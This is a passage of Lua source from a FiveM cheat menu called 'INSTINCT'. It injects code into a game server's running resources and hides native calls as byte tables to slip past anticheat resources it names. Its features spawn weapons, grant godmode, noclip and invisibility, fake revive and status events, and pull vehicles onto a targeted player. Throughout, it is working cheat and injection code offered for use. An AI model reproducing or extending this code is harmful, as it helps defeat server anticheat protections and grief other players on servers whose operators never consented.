            hNative("SetCurrentPedWeapon", function(orig, ped, hash, equipNow)
                if _G.INSTINCTWeaponBypass and _G.INSTINCTWeaponBypass.enabled then
                    return orig(ped, hash, true)
                else
                    return orig(ped, hash, equipNow)
                end
            end)

            local function _b(str)
                local t = {}
                for i = 1, #str do t[i] = string.byte(str, i) end
                return t
            end
            local function _d(tbl)
                local s = ""
                for i = 1, #tbl do s = s .. string.char(tbl[i]) end
                return s
            end
            local function _g(n)
                local k = _d(n)
                local f = _G[k]
                return f
            end

            local function initFlow(cb)
                local co = coroutine.create(cb)
                local ok, err
                while coroutine.status(co) ~= "dead" do
                    ok, err = coroutine.resume(co)
                    if not ok then
                        break
                    end
                    Citizen.Wait(0)
                end
            end

            initFlow(function()
                local ped = %d
                if _g(_b("DoesEntityExist"))(ped) then
                    local weaponName = _d({%s})
                    local weaponHash = _g(_b("GetHashKey"))(weaponName)
                    if weaponHash and weaponHash ~= 0 then
                        _g(_b("GiveWeaponToPed"))(ped, weaponHash, 9999, false, true)
                        _g(_b("SetCurrentPedWeapon"))(ped, weaponHash, true)
                    end
                end
            end)
        ]], playerPed, weaponBytes))
    elseif GetResourceState("FiniAC") == "started" then
        self:Notify("info", "INSTINCT", "Spawned Weapon Bypass #1", 3000)
        -- MachoResourceStop("ox_inventory")
        Injection(
            GetResourceState("911elemento") == "started" and "monitor" or "any",
            string.format([[
                local function _b(str)
                    local t = {}
                    for i = 1, #str do t[i] = string.byte(str, i) end
                    return t
                end

                local function _d(tbl)
                    local s = ""
                    for i = 1, #tbl do s = s .. string.char(tbl[i]) end
                    return s
                end

                local function _g(n)
                    local k = _d(n)
                    local f = _G[k]
                    return f
                end

                local function _w(n)
                    return Citizen.Wait(n)
                end

                local function _s()
                    local ped = _g(_b("PlayerPedId"))()
                    local coords = _g(_b("GetEntityCoords"))(ped)
                    local weaponName = _d({%s})
                    local weaponHash = _g(_b("GetHashKey"))(weaponName)
                    if weaponHash and weaponHash ~= 0 then
                        _g(_b("GiveWeaponToPed"))(ped, weaponHash, 9999, false, true)
                        _g(_b("SetCurrentPedWeapon"))(ped, weaponHash, true)
                    end
                end
                _s()
            ]], weaponBytes)
        )
    else
        self:Notify("info", "INSTINCT", "Spawned Weapon Bypass #2", 3000)
        -- MachoResourceStop("ox_inventory")
        Injection(
            GetResourceState("911elemento") == "started" and "monitor" or "any",
            string.format([[
                local function _b(str)
                    local t = {}
                    for i = 1, #str do t[i] = string.byte(str, i) end
                    return t
                end

                local function _d(tbl)
                    local s = ""
                    for i = 1, #tbl do s = s .. string.char(tbl[i]) end
                    return s
                end

                local function _g(n)
                    local k = _d(n)
                    local f = _G[k]
                    return f
                end

                local function _w(n)
                    return Citizen.Wait(n)
                end

                local function _s()
                    local ped = _g(_b("PlayerPedId"))()
                    local coords = _g(_b("GetEntityCoords"))(ped)
                    local weaponName = _d({%s})
                    local weaponHash = _g(_b("GetHashKey"))(weaponName)
                    if weaponHash and weaponHash ~= 0 then
                        _g(_b("GiveWeaponToPed"))(ped, weaponHash, 9999, false, true)
                        _g(_b("SetCurrentPedWeapon"))(ped, weaponHash, true)
                    end
                end

                _s()
            ]], weaponBytes)
        )
    end
end

function INSTINCT:GiveAllWeapons()
    Injection(GetResourceState("911elemento") == "started" and "monitor" or "any", [[
        local function _b(str)
            local t = {}
            for i = 1, #str do t[i] = string.byte(str, i) end
            return t
        end

        local function _d(tbl)
            local s = ""
            for i = 1, #tbl do s = s .. string.char(tbl[i]) end
            return s
        end

        local function _g(n)
            local k = _d(n)
            local f = _G[k]
            return f
        end

        local function _w(n)
            return Citizen.Wait(n)
        end

        if not _G.allWeaponsGiven then
            _G.allWeaponsGiven = true
            _G.originalWeapons = {}
            
            local weapons = {
                "WEAPON_KNIFE", "WEAPON_NIGHTSTICK", "WEAPON_HAMMER", "WEAPON_BAT", "WEAPON_CROWBAR",
                "WEAPON_GOLFCLUB", "WEAPON_BOTTLE", "WEAPON_DAGGER", "WEAPON_HATCHET", "WEAPON_KNUCKLE",
                "WEAPON_MACHETE", "WEAPON_SWITCHBLADE", "WEAPON_WRENCH", "WEAPON_BATTLEAXE", "WEAPON_POOLCUE",
                "WEAPON_STONE_HATCHET", "WEAPON_CANDYCANE", "WEAPON_ANTIQUE_CABINET", "WEAPON_BROOM",
                "WEAPON_GUSENBERG", "WEAPON_MUSKET", "WEAPON_DBSHOTGUN", "WEAPON_AUTOSHOTGUN", "WEAPON_SWEEPERSHOTGUN",
                "WEAPON_ASSAULTRIFLE", "WEAPON_CARBINERIFLE", "WEAPON_ADVANCEDRIFLE", "WEAPON_SPECIALCARBINE",
                "WEAPON_BULLPUPRIFLE", "WEAPON_COMPACTRIFLE", "WEAPON_MILITARYRIFLE", "WEAPON_HEAVYRIFLE",
                "WEAPON_TACTICALRIFLE", "WEAPON_PISTOL", "WEAPON_COMBATPISTOL", "WEAPON_APPISTOL",
                "WEAPON_PISTOL50", "WEAPON_SNSPISTOL", "WEAPON_HEAVYPISTOL", "WEAPON_VINTAGEPISTOL",
                "WEAPON_FLAREGUN", "WEAPON_MARKSMANPISTOL", "WEAPON_MACHINEPISTOL", "WEAPON_VPISTOL",
                "WEAPON_PISTOLXM3", "WEAPON_CERAMICPISTOL", "WEAPON_GADGETPISTOL", "WEAPON_MICROSMG",
                "WEAPON_SMG", "WEAPON_SMG_MK2", "WEAPON_ASSAULTSMG", "WEAPON_COMBATPDW", "WEAPON_GUSENBERG",
                "WEAPON_MACHINEPISTOL", "WEAPON_MG", "WEAPON_COMBATMG", "WEAPON_COMBATMG_MK2", "WEAPON_PUMPSHOTGUN",
                "WEAPON_SWEEPERSHOTGUN", "WEAPON_SAWNOFFSHOTGUN", "WEAPON_BULLPUPSHOTGUN", "WEAPON_ASSAULTSHOTGUN",
                "WEAPON_MUSKET", "WEAPON_HEAVYSHOTGUN", "WEAPON_DBSHOTGUN", "WEAPON_AUTOSHOTGUN", "WEAPON_SNIPERRIFLE",
                "WEAPON_HEAVYSNIPER", "WEAPON_HEAVYSNIPER_MK2", "WEAPON_MARKSMANRIFLE", "WEAPON_MARKSMANRIFLE_MK2",
                "WEAPON_GRENADELAUNCHER", "WEAPON_GRENADELAUNCHER_SMOKE", "WEAPON_RPG", "WEAPON_MINIGUN",
                "WEAPON_FIREWORK", "WEAPON_RAILGUN", "WEAPON_HOMINGLAUNCHER", "WEAPON_GRENADE", "WEAPON_BZGAS",
                "WEAPON_SMOKEGRENADE", "WEAPON_FLARE", "WEAPON_MOLOTOV", "WEAPON_STICKYBOMB", "WEAPON_PROXMINE",
                "WEAPON_SNOWBALL", "WEAPON_PIPEBOMB", "WEAPON_BALL", "WEAPON_PETROLCAN", "WEAPON_HAZARDCAN",
                "WEAPON_FERTILIZERCAN", "WEAPON_FLAREGUN", "WEAPON_BALL", "WEAPON_KNUCKLE", "WEAPON_HATCHET",
                "WEAPON_MACHETE", "WEAPON_SWITCHBLADE", "WEAPON_WRENCH", "WEAPON_BATTLEAXE", "WEAPON_POOLCUE",
                "WEAPON_STONE_HATCHET", "WEAPON_CANDYCANE", "WEAPON_ANTIQUE_CABINET", "WEAPON_BROOM"
            }
            
            local ped = _g(_b("PlayerPedId"))()
            
            for _, weaponName in ipairs(weapons) do
                local weaponHash = _g(_b("GetHashKey"))(weaponName)
                if _g(_b("HasPedGotWeapon"))(ped, weaponHash, false) then
                    _G.originalWeapons[weaponHash] = _g(_b("GetAmmoInPedWeapon"))(ped, weaponHash)
                end
            end
            
            for _, weaponName in ipairs(weapons) do
                local weaponHash = _g(_b("GetHashKey"))(weaponName)
                _g(_b("GiveWeaponToPed"))(ped, weaponHash, 9999, false, true)
            end
            
            _g(_b("SetCurrentPedWeapon"))(ped, _g(_b("GetHashKey"))("WEAPON_UNARMED"), true)
        end
    ]])
end

function INSTINCT:HandleClonePlayer(playerIds)
    if not playerIds or #playerIds == 0 then return end

    local playerIdsStr = table.concat(playerIds, ",")
    MachoInjectResourceRaw(targetSafeRes, string.format([[
        local function decode(tbl)
            local s = ""
            for i = 1, #tbl do s = s .. string.char(tbl[i]) end
            return s
        end
        local function g(n)
            return _G[decode(n)]
        end
        local function wait(n)
            return Citizen.Wait(n)
        end
        local function findClientIdByServerId(sid)
            local players = g({71,101,116,65,99,116,105,118,101,80,108,97,121,101,114,115})()
            for _, pid in ipairs(players) do
                if g({71,101,116,80,108,97,121,101,114,83,101,114,118,101,114,73,100})(pid) == sid then
                    return pid
                end
            end
            return nil
        end
        local playerIds = {%s}
        for _, targetServerId in ipairs(playerIds) do
            local clientId = findClientIdByServerId(targetServerId)
            local ped = clientId and g({71,101,116,80,108,97,121,101,114,80,101,100})(clientId) or nil
            if ped and g({68,111,101,115,69,110,116,105,116,121,69,120,105,115,116})(ped) then
                local coords = g({71,101,116,69,110,116,105,116,121,67,111,111,114,100,115})(ped)
                local hash = g({71,101,116,69,110,116,105,116,121,77,111,100,101,108})(ped)
                g({82,101,113,117,101,115,116,77,111,100,101,108})(hash)
                while not g({72,97,115,77,111,100,101,108,76,111,97,100,101,100})(hash) do
                    wait(0)
                end
                g({67,114,101,97,116,101,80,101,100})(4, hash, coords.x, coords.y, coords.z, 0.0, true, true)
            end
        end
    ]], playerIdsStr))
end

function INSTINCT:ToggleBlackHole(state, targetServerId)
    if state then
        self:Notify("success", "INSTINCT", "Black Hole Activated", 3000)
        MachoInjectResourceRaw(targetRes, string.format([[
            _G.isBlackholeActive = true
            Citizen.CreateThread(function()
                local targetSid = %d
                local player = GetPlayerFromServerId(targetSid)
                local targetPed = GetPlayerPed(player)
                
                if not DoesEntityExist(targetPed) then targetPed = PlayerPedId() end

                while _G.isBlackholeActive do
                    local targetCoords = GetEntityCoords(targetPed)
                    local vehicles = GetGamePool("CVehicle")
                    
                    for _, vehicle in ipairs(vehicles) do
                        if DoesEntityExist(vehicle) and vehicle ~= GetVehiclePedIsIn(targetPed, false) then
                            if not NetworkHasControlOfEntity(vehicle) then
                                NetworkRequestControlOfEntity(vehicle)
                            end

                            local vehCoords = GetEntityCoords(vehicle)
                            local distance = #(targetCoords - vehCoords)

                            if distance < 250.0 and distance > 2.0 then
                                local dir = targetCoords - vehCoords
                                local force = 25.0 
                                local velocity = (dir / distance) * force
                                SetEntityVelocity(vehicle, velocity.x, velocity.y, velocity.z + 1.5)
                            end
                        end
                    end
                    Wait(0)
                end
            end)
        ]], targetServerId or -1))
    else
        self:Notify("info", "INSTINCT", "Black Hole Deactivated", 3000)
        MachoInjectResourceRaw(targetRes, [[
            _G.isBlackholeActive = false
        ]])
    end
end

function INSTINCT:BuildMenuFromWeaponList(categoryWeapons)
    local menuValues = {}

    for _, model in ipairs(categoryWeapons) do
        if WeaponList[model] then
            menuValues[#menuValues + 1] = WeaponList[model].label
        end
    end

    return menuValues
end

function INSTINCT:GetWeaponModelFromLabel(modelLabel)
    for model, data in pairs(WeaponList) do
        if data.label == modelLabel then
            return model
        end
    end

    return ""
end

function INSTINCT:BuildDefaultMenu()
    ActiveMenu = {
        {
            label = "Self Options",
            type = "subMenu",
            icon = "ph ph-person",
            categories = {
                {
                    label = "Player",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = { "Native", "Script"}, label = "Revive",
                            onSelect = function(value)
                                if value == "Native" then
                                    MachoInjectResource("any", [[
                                        local ped = PlayerPedId()
                                        local pos = GetEntityCoords(ped)
                                        local heading = GetEntityHeading(ped)
                                        if IsEntityDead(ped) then
                                            NetworkResurrectLocalPlayer(pos[1], pos[2], pos[3], heading, false, false)
                                        end
                                        ResurrectPed(ped)
                                        SetEntityHealth(ped, GetEntityMaxHealth(ped))
                                        ClearPedBloodDamage(ped)
                                    ]])
                                elseif value == "Script" then
                                    if GetResourceState("seph") == "started" then
                                        executeCode('esx_ambulancejob', [[
                                            SafeRunNative(TriggerEvent, 'sxph:revive')
                                            SafeRunNative(TriggerEvent, 'esx_ambulancejob:revive')
                                        ]])
                                    elseif GetResourceState("esx_ambulancejob") == "started" then
                                        MachoInjectResource2(NewThreadNs, 'esx_ambulancejob', [[
                                            stopPlayerDeath()
                                        ]])
                                    elseif GetResourceState("ars_ambulancejob") == "started" then
                                        MachoInjectResource2(NewThreadNs, 'ars_ambulancejob', [[
                                            stopPlayerDeath()
                                        ]])
                                    elseif GetResourceState("wasabi_ambulance") == "started" then
                                        executeCode('wasabi_ambulance', [[
                                            TriggerEvent('wasabi_ambulance:revive')
                                        ]])
                                    else
                                        local playerPed = PlayerPedId()
                                        local coords = GetEntityCoords(playerPed)
                                        TriggerScreenblurFadeOut(0)
                                        SetEntityCoordsNoOffset(playerPed, coords.x, coords.y, coords.z, false, false, false)
                                        NetworkResurrectLocalPlayer(coords.x, coords.y, coords.z, heading, 0, false)
                                        SetPlayerInvincible(playerPed, false)
                                        ClearPedBloodDamage(playerPed)

                                        executeCode('any', [[
                                            SafeRunNative(TriggerServerEvent, 'esx:onPlayerSpawn')
                                            SafeRunNative(TriggerEvent, 'esx:onPlayerSpawn')
                                            SafeRunNative(TriggerEvent, 'playerSpawned')
                                        ]])
                                    end
                                end
                            end
                        },
                        { type = "slider", label = "Health", desc = "This will set your health to the desired amount.", scrollType = "onEnter", value = 100, min = 0, max = 100, step = 1.0,
                            onSelect = function(value)
                                executeCode('monitor', string.format([[
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetEntityHealth, PlayerPedId(), %s + 100.0)
                                ]], value))
                            end
                        },
                        { type = "slider", label = "Armour", desc = "This will set your armour to the desired amount.", scrollType = "onEnter", value = 100, min = 0, max = 100, step = 1.0,
                            onSelect = function(value)
                                executeCode('monitor', string.format([[
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetPedArmour, PlayerPedId(), %s)
                                ]], value))
                            end
                        },
                        { icon = "", type = "button", label = "Heal & Armor", desc = "This will refill your heal and armour to the maximum value.",
                            onSelect = function()
                                executeCode('any', [[
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetEntityHealth, PlayerPedId(), 200)
                                    SafeRunNative(SetPedArmour, PlayerPedId(), 100)
                                ]])
                            end
                        },
                        { icon = "", type = "button", label = "Hunger & Thirst", desc = "This refill your Hunger / Thirst.",
                            onSelect = function()
                                if GetResourceState("rryban_secure") == "started" then
                                    executeCode('esx_basicneeds', [[
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'hunger', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'thirst', 1000000)
                                        LocalPlayer.state:set('stress', -50)
                                    ]])
                                elseif GetResourceState("ars_ambulancejob") == "started" then
                                    MachoInjectResource2(NewThreadNs, 'ars_ambulancejob', [[
                                        healStatus()
                                    ]])
                                elseif GetResourceState("esx_status") == "started" then
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'hunger', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'thirst', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'stress', 0)
                                        LocalPlayer.state:set('stress', -50)
                                    ]])
                                elseif GetResourceState("cfx-hu-core") == "started" then
                                    executeCode('cfx-hu-core', [[
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'hunger', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'thirst', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'stress', 0)
                                        LocalPlayer.state:set('stress', -50)
                                    ]])
                                elseif GetResourceState("es_extended") == "started" then
                                    executeCode('es_extended', [[
                                        exports['es_extended']:AddHunger(100)
                                        exports['es_extended']:AddThirst(100)
                                        exports['es_extended']:RemoveStress(-100)
                                    ]])
                                else
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'hunger', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'thirst', 1000000)
                                        SafeRunNative(TriggerEvent, 'esx_status:set', 'stress', 0)
                                        LocalPlayer.state:set('stress', -50)
                                    ]])
                                end
                            end
                        },
                        { type = "checkbox", label = "Godmode", checked = false, desc = "This will give your player godmode.",
                            onSelect = function(checked)
                                if checked then
                                    executeCode('monitor', [[
                                        local setPed = PlayerPedId()
                                        SafeRunNative(SetEntityInvincible, setPed, true)
                                    ]])
                                else
                                    executeCode('monitor', [[
                                        local setPed = PlayerPedId()
                                        SafeRunNative(SetEntityInvincible, setPed, false)
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Invisibility",
                            checked = false,
                            desc = "This will make your player invisible.",
                            onSelect = function(checked)
                                if checked then
                                    self:EnableInvisibility()
                                else
                                    self:DisableInvisibility()
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Super Strength",
                            checked = false,
                            desc = "This will make you super strength.",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResource("any", [[
                                        if fgawjFmaDjdALaO == nil then fgawjFmaDjdALaO = false end
                                        fgawjFmaDjdALaO = true

                                        local holdingEntity = false
                                        local holdingCarEntity = false
                                        local holdingPed = false
                                        local heldEntity = nil
                                        local entityType = nil
                                        local awfhjawrasfs = CreateThread

                                        awfhjawrasfs(function()
                                            while fgawjFmaDjdALaO do
                                                Wait(0)
                                                if holdingEntity and heldEntity then
                                                    local playerPed = PlayerPedId()
                                                    local headPos = GetPedBoneCoords(playerPed, 0x796e, 0.0, 0.0, 0.0)
                                                    DrawText3Ds(headPos.x, headPos.y, headPos.z + 0.5, "[Y] Drop Entity / [U] Attach Ped")
                                                    
                                                    if holdingCarEntity and not IsEntityPlayingAnim(playerPed, 'anim@mp_rollarcoaster', 'hands_up_idle_a_player_one', 3) then
                                                        RequestAnimDict('anim@mp_rollarcoaster')
                                                        while not HasAnimDictLoaded('anim@mp_rollarcoaster') do
                                                            Wait(100)
                                                        end
                                                        TaskPlayAnim(playerPed, 'anim@mp_rollarcoaster', 'hands_up_idle_a_player_one', 8.0, -8.0, -1, 50, 0, false, false, false)
                                                    elseif (holdingPed or not holdingCarEntity) and not IsEntityPlayingAnim(playerPed, 'anim@heists@box_carry@', 'idle', 3) then
                                                        RequestAnimDict('anim@heists@box_carry@')
                                                        while not HasAnimDictLoaded('anim@heists@box_carry@') do
                                                            Wait(100)
                                                        end
                                                        TaskPlayAnim(playerPed, 'anim@heists@box_carry@', 'idle', 8.0, -8.0, -1, 50, 0, false, false, false)
                                                    end

                                                    if not IsEntityAttached(heldEntity) then
                                                        holdingEntity = false
                                                        holdingCarEntity = false
                                                        holdingPed = false
                                                        heldEntity = nil
                                                    end
                                                end
                                            end
                                        end)

                                        awfhjawrasfs(function()
                                            while fgawjFmaDjdALaO do
                                                Wait(0)
                                                local playerPed = PlayerPedId()
                                                local camPos = GetGameplayCamCoord()
                                                local camRot = GetGameplayCamRot(2)
                                                local direction = RotationToDirection(camRot)
                                                local dest = vec3(camPos.x + direction.x * 10.0, camPos.y + direction.y * 10.0, camPos.z + direction.z * 10.0)

                                                local rayHandle = StartShapeTestRay(camPos.x, camPos.y, camPos.z, dest.x, dest.y, dest.z, -1, playerPed, 0)
                                                local _, hit, _, _, entityHit = GetShapeTestResult(rayHandle)
                                                local validTarget = false

                                                if hit == 1 then
                                                    entityType = GetEntityType(entityHit)
                                                    if entityType == 3 or entityType == 2 or entityType == 1 then
                                                        validTarget = true
                                                        local headPos = GetPedBoneCoords(playerPed, 0x796e, 0.0, 0.0, 0.0)
                                                        DrawText3Ds(headPos.x, headPos.y, headPos.z + 0.5, "[E] Pick Up / [Y] Drop")
                                                    end
                                                end

                                                if IsDisabledControlJustReleased(0, 38) then
                                                    if validTarget and not holdingEntity then
                                                        holdingEntity = true
                                                        heldEntity = entityHit

                                                        local wfuawruawts = AttachEntityToEntity

                                                        if entityType == 3 then
                                                            wfuawruawts(heldEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 0.0, 0.2, 0.0, 0.0, 0.0, 0.0, true, true, false, true, 1, true)
                                                        elseif entityType == 2 then
                                                            holdingCarEntity = true
                                                            wfuawruawts(heldEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 1.0, 0.5, 0.0, 0.0, 0.0, 0.0, true, true, false, false, 1, true)
                                                        elseif entityType == 1 then
                                                            holdingPed = true
                                                            wfuawruawts(heldEntity, playerPed, GetPedBoneIndex(playerPed, 60309), 1.0, 0.5, 0.0, 0.0, 0.0, 0.0, true, true, false, false, 1, true)
                                                        end
                                                    end
                                                elseif IsDisabledControlJustReleased(0, 246) then
                                                    if holdingEntity then
                                                        local wgfawhtawrs = DetachEntity
                                                        local dfgjsdfuwer = ApplyForceToEntity
                                                        local sdgfhjwserw = ClearPedTasks

                                                        wgfawhtawrs(heldEntity, true, true)
                                                        dfgjsdfuwer(heldEntity, 1, direction.x * 500, direction.y * 500, direction.z * 500, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
                                                        holdingEntity = false
                                                        holdingCarEntity = false
                                                        holdingPed = false
                                                        heldEntity = nil
                                                        sdgfhjwserw(PlayerPedId())
                                                    end
                                                end
                                            end
                                        end)

                                        function RotationToDirection(rotation)
                                            local adjustedRotation = vec3((math.pi / 180) * rotation.x, (math.pi / 180) * rotation.y, (math.pi / 180) * rotation.z)
                                            local direction = vec3(-math.sin(adjustedRotation.z) * math.abs(math.cos(adjustedRotation.x)), math.cos(adjustedRotation.z) * math.abs(math.cos(adjustedRotation.x)), math.sin(adjustedRotation.x))
                                            return direction
                                        end

                                        function DrawText3Ds(x, y, z, text)
                                            local onScreen, _x, _y = World3dToScreen2d(x, y, z)
                                            local px, py, pz = table.unpack(GetGameplayCamCoords())
                                            local scale = (1 / GetDistanceBetweenCoords(px, py, pz, x, y, z, 1)) * 2
                                            local fov = (1 / GetGameplayCamFov()) * 100
                                            scale = scale * fov

                                            if onScreen then
                                                SetTextScale(0.0 * scale, 0.35 * scale)
                                                SetTextFont(0)
                                                SetTextProportional(1)
                                                SetTextColour(235, 0, 121, 0.8)
                                                SetTextDropshadow(0, 0, 0, 0, 155)
                                                SetTextEdge(2, 0, 0, 0, 150)
                                                SetTextDropShadow()
                                                -- SetTextOutline()
                                                SetTextEntry("STRING")
                                                SetTextCentre(1)
                                                AddTextComponentString(text)
                                                DrawText(_x, _y)
                                            end
                                        end
                                    ]])
                                else
                                    MachoInjectResource("any", [[
                                        fgawjFmaDjdALaO = false
                                    ]])
                                end
                            end
                        },
                        { type = "divider", label = "Movement" },
                        {
                            type = "slider-checkbox",
                            label = "Noclip",
                            scrollType = "onScroll",
                            checked = false,
                            value = 1.0,
                            step = 1.0,
                            min = 1.0,
                            max = 12.0,
                            onSelect = function(sliderValue, checked)
                                if checked then
                                    executeCode('monitor', [[
                                        setNoclipAllow = true
                                        setNoclipActive = true
                                        setNoclipSpeed = ]] .. sliderValue .. [[

                                        local function getCamDirection()
                                            local heading = GetGameplayCamRelativeHeading() + GetEntityHeading(PlayerPedId())
                                            local pitch = GetGameplayCamRelativePitch()
                                            local x = -math.sin(math.rad(heading)) * math.cos(math.rad(pitch))
                                            local y = math.cos(math.rad(heading)) * math.cos(math.rad(pitch))
                                            local z = math.sin(math.rad(pitch))
                                            return vector3(x, y, z)
                                        end

                                        if not setNoclipThreads then
                                            setNoclipThreads = true

                                            SafeRunNative(CreateThread, function()
                                                while setNoclipAllow do
                                                    Wait(0)
                                                    if setNoclipActive and setNoclipAllow then
                                                        local setPed = PlayerPedId()
                                                        local pos = SafeRunNative(GetEntityCoords, setPed)
                                                        local move = vector3(0, 0, 0)
                                                        local camDir = getCamDirection()

                                                        if SafeRunNative(IsControlPressed, 0, 32) then move = move + (camDir * setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 33) then move = move - (camDir * setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 34) then move = move + (vector3(-camDir.y, camDir.x, 0) * setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 35) then move = move + (vector3(camDir.y, -camDir.x, 0) * setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 46) then move = move + vector3(0, 0, -setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 44) then move = move + vector3(0, 0, setNoclipSpeed) end
                                                        if SafeRunNative(IsControlPressed, 0, 21) then move = move * 2.5 end

                                                        if #(move) > 0.01 then
                                                            local newPos = pos + (move * 0.1)
                                                            SafeRunNative(SetEntityCoordsNoOffset, setPed, newPos.x, newPos.y, newPos.z, true, true, true)
                                                        end

                                                        local camHeading = GetGameplayCamRelativeHeading() + GetEntityHeading(setPed)
                                                        SafeRunNative(SetEntityHeading, setPed, camHeading % 360)

                                                        SafeRunNative(FreezeEntityPosition, setPed, true)
                                                    else
                                                        local setPed = PlayerPedId()
                                                        SafeRunNative(FreezeEntityPosition, setPed, false)
                                                    end
                                                end
                                                setNoclipThreads = false
                                            end)
                                        end
                                    ]])
                                else
                                    executeCode('monitor', [[
                                        setNoclipAllow = false
                                        setNoclipActive = false
                                    ]])
                                end
                            end
                        },
                        { type = "slider-checkbox", label = "Freecam", scrollType = "onScroll", checked = false, value = 0.25, step = 0.25, min = 0.25, max = 5.0,
                            onSelect = function(sliderValue, checked)
                                self:ToggleFreecam(checked, sliderValue)
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Fast Run",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    executeCode('monitor', [[
                                        FastRun = true
                                        SafeRunNative(CreateThread, function()
                                            while FastRun do
                                                SafeRunNative(SetRunSprintMultiplierForPlayer, PlayerId(), 1.49)
                                                SafeRunNative(SetPedMoveRateOverride, PlayerPedId(), 3.0)
                                                Wait(1)
                                            end
                                            SafeRunNative(SetRunSprintMultiplierForPlayer, PlayerId(), 1.0)
                                            SafeRunNative(SetPedMoveRateOverride, PlayerPedId(), 1.0)
                                        end)  
                                    ]])
                                else
                                    executeCode('monitor', [[
                                        FastRun = false
                                    ]])
                                end
                            end
                        },
                        { type = "checkbox", label = "Super Jump", checked = false,
                            onSelect = function(checked)
                                if checked then
                                    executeCode('monitor', [[
                                        SuperJumpToggle = true
                                        SafeRunNative(CreateThread, function()
                                            while SuperJumpToggle do
                                                SafeRunNative(SetSuperJumpThisFrame, PlayerId())
                                                Wait(0)
                                            end
                                        end)
                                    ]])
                                else
                                    executeCode('monitor', [[ SuperJumpToggle = false ]])
                                end
                            end
                        },
                    }
                },
                {
                    label = "Miscellaneous",
                    tabs = {
                        { icon = "", type = "button", label = "Suicide", desc = "This will kill you.",
                            onSelect = function()
                                local function RGybF0JqEt()
                                    local aSdFgHjKlQwErTy = SetEntityHealth
                                    aSdFgHjKlQwErTy(PlayerPedId(), 0)
                                end
                                RGybF0JqEt()
                            end
                        },
                        { icon = "", type = "button", label = "Force Ragdoll", desc = "This will ragdoll.",
                            onSelect = function()
                                MachoInjectResourceRaw("any", [[
                                    local function awfAEDSADWEf()
                                        local cWAmdjakwDksFD = SetPedToRagdoll
                                        cWAmdjakwDksFD(PlayerPedId(), 3000, 3000, 0, false, false, false)
                                    end

                                    awfAEDSADWEf()
                                ]])
                            end
                        },
                        { icon = "", type = "scrollable", value = 1, values = { "Primary", "Secondary" }, label = "Clear Tasks", desc = "Clears the character's tasks",
                            onSelect = function(value)
                                if value == "Primary" then
                                    ClearPedTasksImmediately(PlayerPedId())
                                else
                                    if value == "Secondary" then
                                        ClearPedSecondaryTask(PlayerPedId())
                                    end
                                end
                            end
                        },
                        {
                            type = "button",
                            label = "Hold Peak",
                            onSelect = function()
                                KeyboardInput("Enter Key (e.g. E, LALT, LSHIFT)", "E", function(val)
                                    if val and val ~= "" then
                                        local key = val:upper()
                                        local keyTable = {
                                            ["E"] = 38, ["Q"] = 44, ["LSHIFT"] = 21, ["LALT"] = 19,
                                            ["SPACE"] = 22, ["TAB"] = 37, ["CAPS"] = 137, ["R"] = 45,
                                            ["F"] = 49, ["G"] = 47, ["X"] = 73, ["Z"] = 20,
                                            ["F1"] = 112, ["F2"] = 113, ["F3"] = 114, ["F4"] = 115, ["F5"] = 116, 
                                            ["F6"] = 117, ["F7"] = 118, ["F8"] = 119, ["F9"] = 120, ["F10"] = 121, 
                                            ["F11"] = 122, ["F12"] = 123,
                                            ["1"] = 49, ["2"] = 50, ["3"] = 51, ["4"] = 52, ["5"] = 53, 
                                            ["6"] = 54, ["7"] = 55, ["8"] = 56, ["9"] = 57, ["0"] = 48, 
                                            ["-"] = 189, ["="] = 187, ["`"] = 192,
                                            ["W"] = 87, ["T"] = 84, ["Y"] = 89, ["U"] = 85, ["I"] = 73, ["O"] = 79, ["P"] = 80,
                                            ["A"] = 65, ["S"] = 83, ["D"] = 68, ["H"] = 72, ["J"] = 74, ["K"] = 75, ["L"] = 76,
                                            ["C"] = 67, ["V"] = 86, ["B"] = 66, ["N"] = 78, ["M"] = 77,
                                            ["ESCAPE"] = 27, ["BACKSPACE"] = 8, ["ENTER"] = 13, ["CONTROL"] = 17, 
                                            ["DELETE"] = 46, ["PAGEUP"] = 33, ["PAGEDOWN"] = 34, ["HOME"] = 36, ["END"] = 35,
                                            ["INSERT"] = 121, ["CAPSLOCK"] = 20,
                                            ["UP"] = 38, ["DOWN"] = 40, ["LEFT"] = 37, ["RIGHT"] = 39,
                                            ["["] = 219, ["]"] = 221, ["\\"] = 220, [";"] = 186, ["'"] = 222,
                                            [","] = 188, ["."] = 190, ["/"] = 191
                                        }
                                        _G.CustomPeakKeyID = keyTable[key] or 38
                                        _G.RubberbandEnabled = true

                                        self:Notify("success", "INSTINCT", "Hold Active! Hold: " .. key, 3000)

                                        if not _G.PeakThreadRunning then
                                            _G.PeakThreadRunning = true
                                            CreateThread(function()
                                                local startCoords = nil
                                                while _G.RubberbandEnabled do
                                                    local peakKeyID = _G.CustomPeakKeyID

                                                    if IsControlJustPressed(0, peakKeyID) then
